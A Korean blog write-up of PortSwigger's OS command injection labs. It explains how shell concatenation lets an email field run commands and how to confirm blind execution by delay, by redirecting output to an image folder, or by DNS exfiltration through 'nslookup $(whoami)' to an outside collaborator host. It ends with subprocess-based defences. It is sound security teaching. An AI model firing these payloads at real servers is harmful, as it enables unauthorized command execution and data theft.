+++
date = '2026-10-01T20:30:00+09:00'
draft = false
title = '[Lab] PortSwigger OS Command Injection - 출력 유무에 따른 실행 확인 방법 분석'
summary = "PortSwigger OS Command Injection 5문제에서 입력이 셸 명령으로 실행되는 이유를 확인하고, 출력이 보이지 않을 때 실행 여부와 결과를 확인하는 방법을 정리"
toc = true
tags = ["OS Command Injection", "Blind OS Command Injection", "OAST", "PortSwigger"]
+++

---

## 들어가며

사이트에 문의를 남길 때는 이름과 이메일, 내용을 적는다. [이 문제](/write-up/portswigger/os-command-injection/blind-os-command-injection-with-time-delays/)에서는 이메일 칸에 다음과 같이 적어 보내면 응답이 10초 늦게 온다.

```text
hacker@evil-user.net;sleep 10;
```

`sleep 10`은 10초 동안 기다리는 리눅스 명령이다. 이메일 주소 뒤에 적은 글자가 서버에서 명령으로 실행된 것이다.

> 이메일 주소를 적는 칸에서 왜 명령이 실행될까?

---

## 한 줄로 이어 붙인 명령

문의가 들어오면 서버는 담당자에게 메일을 보내야 한다. 이때 메일을 보내는 코드를 직접 만들지 않고, 서버에 설치된 메일 프로그램을 실행하는 경우가 있다. PortSwigger는 [다음과 같은 명령](https://portswigger.net/web-security/os-command-injection)을 예로 든다.

```bash
mail -s "This site is great" -aFrom:peter@normal-user.net feedback@vulnerable-website.com
```

`peter@normal-user.net`이 있는 자리에 사용자가 적은 이메일이 들어간다. 이 한 줄을 받은 셸은 어디까지가 이메일이고 어디부터가 명령인지 알 수 없고, 줄 전체를 명령의 문법으로 읽는다. 문법에서 `;`는 명령이 끝나는 자리이므로 그 뒤에 적은 `sleep 10`은 새로운 명령이 된다.

그렇다면 이메일을 따옴표로 감싸면 막을 수 있을까? 입력이 들어가는 자리를 `x`라고 하고, 따옴표만 바꿔 가며 확인한 결과는 다음과 같다.

| 넣은 값 | `x` | `"x"` | `'x'` |
| --- | :---: | :---: | :---: |
| `1;whoami` | **O** | X | X |
| `$(whoami)` | **O** | **O** | X |
| `1";whoami;"` | X | **O** | X |
| `1';whoami;'` | X | X | **O** |

*`whoami`가 실행되면 O. `sh`에서 `echo` 뒤에 입력을 넣어 확인한 결과*

따옴표로 감싸면 `;`는 글자가 된다. 하지만 큰따옴표 안에서도 `$(...)`는 실행되고, 따옴표를 직접 닫으면 다시 명령이 이어진다. 어떤 자리에서도 안전한 따옴표는 없었다.

---

## 출력이 보이지 않는 명령

명령이 실행되는지 가장 쉽게 확인하는 방법은 출력을 보는 것이다. [재고를 조회하는 문제](/write-up/portswigger/os-command-injection/os-command-injection-simple-case/)에서는 `storeId`에 `1;whoami`를 넣으면 재고 수량이 나오던 자리에 서버의 사용자 이름이 나온다.

```text
peter-IBpHNv
```

문의 기능의 이메일 칸에 같은 값을 넣으면 아무것도 나오지 않는다. 메일을 보내는 명령의 출력은 사용자에게 보여 줄 이유가 없기 때문이다. 도입에서 `sleep`을 쓴 것도 출력 대신 응답 시간으로 확인하기 위해서였다.

`sleep`으로 명령이 실행된다는 것은 알 수 있다. 하지만 그 서버의 사용자 이름이 무엇인지까지는 알 수 없다. 출력은 분명히 만들어졌을 텐데 어디서 볼 수 있을까?

---

## 이미지 폴더에 저장한 출력

[세 번째 문제](/write-up/portswigger/os-command-injection/blind-os-command-injection-with-output-redirection/)의 문의 기능도 출력을 보여 주지 않는다. 그런데 이 사이트는 상품 이미지를 `/image?filename=48.jpg`로 불러온다. 이미지가 있는 폴더에 명령의 출력을 저장하면 같은 주소로 읽을 수 있다.

```text
;whoami > /var/www/images/o.jpg;
```

이메일 칸에 이렇게 적어 보낸 다음 `/image?filename=o.jpg`를 열면 이미지 대신 `peter-HjH3BQ`가 나온다. 이름만 `.jpg`이고 내용은 `whoami`의 출력이다.

[SQL Injection](/lab/portswigger-sql-injection/)에서는 결과가 보이지 않을 때 응답 시간으로 20자를 알아내는 데 168번의 요청이 필요했다. 명령을 실행할 수 있으면 출력을 어디로 보낼지도 정할 수 있어서, 저장하고 읽는 요청 두 번으로 끝났다.

대신 조건이 있다. 명령을 실행하는 사용자가 그 폴더에 쓸 수 있어야 하고, 폴더의 위치도 알아야 한다. 이 문제에서는 설명에 위치가 적혀 있었다.

---

## 응답 시간이 그대로일 때

[네 번째 문제](/write-up/portswigger/os-command-injection/blind-os-command-injection-with-out-of-band-interaction/)에서는 `sleep`을 넣어도 응답이 늦어지지 않는다. 그렇다면 명령이 실행되지 않은 걸까?

이 문제의 서버는 명령을 따로 실행시켜 두고 바로 응답한다. `sleep 3`을 넣은 같은 명령을 두 가지로 실행해 보면 차이가 분명하다.

| 서버가 명령을 실행한 방법 | 응답까지 걸린 시간 |
| --- | --- |
| 끝날 때까지 기다림 | 3.00초 |
| 기다리지 않음 | 0.00초 |

두 경우 모두 `sleep 3`은 실행되었다. 응답 시간이 그대로라는 것만으로는 명령이 실행되지 않았다고 할 수 없다.

그래서 이 문제에서는 응답이 아닌 다른 곳에서 흔적을 찾는다. 도메인 이름을 조회하는 `nslookup`을 실행시키고, 그 조회가 내가 가진 도메인의 서버에 도착하는지 본다.

```text
;nslookup <collaborator-id>.oastify.com;
```

조회가 도착하면 명령이 실행된 것이다. 여기에 앞의 표에서 본 `$(...)`를 더하면 출력까지 받을 수 있다. [마지막 문제](/write-up/portswigger/os-command-injection/blind-os-command-injection-with-out-of-band-data-exfiltration/)에서 보낸 값은 다음과 같다.

```text
;nslookup $(whoami).<collaborator-id>.oastify.com;
```

셸은 `$(whoami)`를 먼저 실행해 출력으로 바꾼 다음 `nslookup`을 실행한다. 그래서 도착한 조회의 맨 앞에 `peter-OLffNz`가 붙어 있다.

---

## 응답이 없을 때의 순서

다섯 문제는 출력을 확인하는 자리가 점점 멀어지는 순서로 되어 있다. 진단할 때도 가까운 곳부터 확인하면 된다.

| 확인할 자리 | 보낼 값 |
| --- | --- |
| 응답 본문 | `;whoami` |
| 응답 시간 | `;sleep 10;` |
| 외부로 나가는 조회 | `;nslookup $(whoami).<id>…;` |
| 웹에서 읽을 수 있는 파일 | `;whoami > <폴더>/o.jpg;` |

파일을 마지막에 둔 것은 서버에 흔적이 남기 때문이다. 시간이나 외부 조회로 실행이 확인되었다면 파일까지 만들 필요는 없다고 생각한다.

`;whoami`가 통하지 않으면 따옴표 안에 들어갔을 수 있으니 `$(whoami)`와 따옴표를 닫는 값도 함께 보낸다. 문의 기능처럼 칸이 여러 개라면 한 번에 하나씩 바꿔야 어느 칸이 명령에 들어가는지 알 수 있다. 이 문제들에서는 이메일 칸이었다.  
시간으로 확인할 때는 정상 요청의 응답 시간과 비교하고, `sleep`의 초를 바꾸면 응답 시간도 따라 바뀌는지 본다.

---

## 마치며

이메일 칸에서 명령이 실행된 것은 서버가 이메일과 명령을 한 줄의 글자로 이어 셸에 넘겼기 때문이다. 셸이 읽을 때는 이미 둘을 구분할 방법이 없다.

그러니 이어 붙이지 않으면 된다. 셸을 거치지 않고 프로그램 이름과 값을 따로 넘기면, 앞의 표에 있는 네 가지 입력은 모두 실행되지 않고 글자로 출력된다.

```python
subprocess.run(['echo', value])
```

`;`나 `$`를 찾아 막는 것보다 이 방법이 먼저다. 다만 `-`로 시작하는 값은 프로그램의 옵션으로 읽힐 수 있으므로, 이메일이라면 이메일 형식인지까지 확인해야 한다.  
메일 발송처럼 라이브러리로 할 수 있는 일이라면 외부 명령을 아예 쓰지 않는 편이 가장 낫다.

---

> 참고자료  
> https://portswigger.net/web-security/os-command-injection  
> https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html  
> https://docs.python.org/3/library/subprocess.html#security-considerations
